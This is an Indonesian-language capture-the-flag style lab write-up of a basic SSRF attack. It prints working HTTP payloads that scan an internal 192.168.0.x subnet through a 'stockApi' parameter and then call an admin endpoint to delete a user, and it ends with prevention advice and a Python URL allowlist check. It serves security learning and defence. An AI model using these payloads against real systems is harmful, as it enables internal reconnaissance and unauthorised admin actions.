# Basic SSRF against another back-end system

**Topik:** SSRF | **Level:** Apprentice | **Tanggal:** 2026-12-31

## Celahnya apa

Server-Side Request Forgery (SSRF) ke jaringan internal. Fitur **Check stock** menerima URL penuh dari parameter `stockApi` tanpa validasi, sehingga kita bisa memindai subnet internal `192.168.0.X:8080` untuk menemukan panel admin di server back-end lain dan menghapus user `carlos`.

## Petunjuk awal

- Klik **Check stock** mengirim `POST /product/stock` dengan parameter `stockApi` berisi alamat IP internal (mis. `http://192.168.0.1:8080/product/stock/check?productId=1&storeId=1`).
- Aplikasi bisa berkomunikasi dengan jaringan privat `192.168.0.0/24` di port `8080`.

## Yang kucoba

| No | Percobaan | Hasil |
|----|-----------|-------|
| 1 | Intercept `POST /product/stock`, kirim ke **Burp Intruder** | Terlihat `stockApi` mengarah ke IP internal `192.168.0.1:8080`. |
| 2 | Fuzz oktet terakhir `http://192.168.0.§1§:8080/admin` (Numbers `1`–`255`, step `1`) | Mayoritas gagal/timeout (`500`/`404`), satu IP mengembalikan `200 OK` berisi halaman admin. |
| 3 | Kirim `stockApi=http://192.168.0.X:8080/admin/delete?username=carlos` di **Repeater** | User `carlos` terhapus dan lab selesai. |

## Payload yang berhasil

Scan IP internal di Burp Intruder:

```http
POST /product/stock HTTP/1.1
Content-Type: application/x-www-form-urlencoded

stockApi=http://192.168.0.§1§:8080/admin
```

Setelah IP admin ditemukan (ganti `X` dengan oktet yang berhasil):

```http
POST /product/stock HTTP/1.1
Content-Type: application/x-www-form-urlencoded

stockApi=http://192.168.0.X:8080/admin/delete?username=carlos
```

## Kenapa berhasil

1. Server mem-fetch URL bebas dari parameter `stockApi` tanpa allowlist host maupun pembatasan ke jaringan privat (`192.168.0.0/24`).
2. Server back-end internal tidak menerapkan autentikasi/otorisasi pada `/admin` karena berasumsi hanya bisa diakses dari jaringan internal.

## Dampak di dunia nyata

- **Network reconnaissance internal:** attacker bisa memetakan host, port, dan layanan aktif di subnet privat dari internet.
- **Pengambilalihan layanan internal:** dashboard admin, API microservice, atau service sensitif lain yang tidak diautentikasi bisa langsung diakses atau dimanipulasi.

## Cara mencegah

- Jangan terima URL bebas dari klien — terima ID saja lalu susun URL di server menggunakan host tetap.
- Jika harus mem-fetch URL eksternal, gunakan **allowlist domain/IP**, blokir IP privat/loopback/link-local (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, `127.0.0.0/8`, `169.254.169.254`) setelah DNS resolution, dan matikan HTTP redirect otomatis.
- Terapkan **zero-trust / autentikasi** di setiap layanan internal, jangan mengandalkan isolasi jaringan saja.

```python
import ipaddress
import socket
from urllib.parse import urlparse


def is_safe_url(url: str, allowed_hosts: set[str]) -> bool:
    parsed = urlparse(url)
    if parsed.scheme != "https" or parsed.hostname not in allowed_hosts:
        return False
    ip = ipaddress.ip_address(socket.gethostbyname(parsed.hostname))
    return not (ip.is_private or ip.is_loopback or ip.is_link_local)
```

## Pelajaran

- **Hal baru:** SSRF tidak hanya bisa menarget `localhost`, tapi juga bisa dipakai sebagai scanner untuk menemukan dan menyerang host lain di jaringan internal.
- **Yang akan kucek lebih dulu lain kali:** Jika parameter URL mengarah ke IP privat (mis. `192.168.x.x`, `10.x.x.x`), catat subnet dan port-nya lalu fuzz rentang IP tersebut dengan Intruder/script.
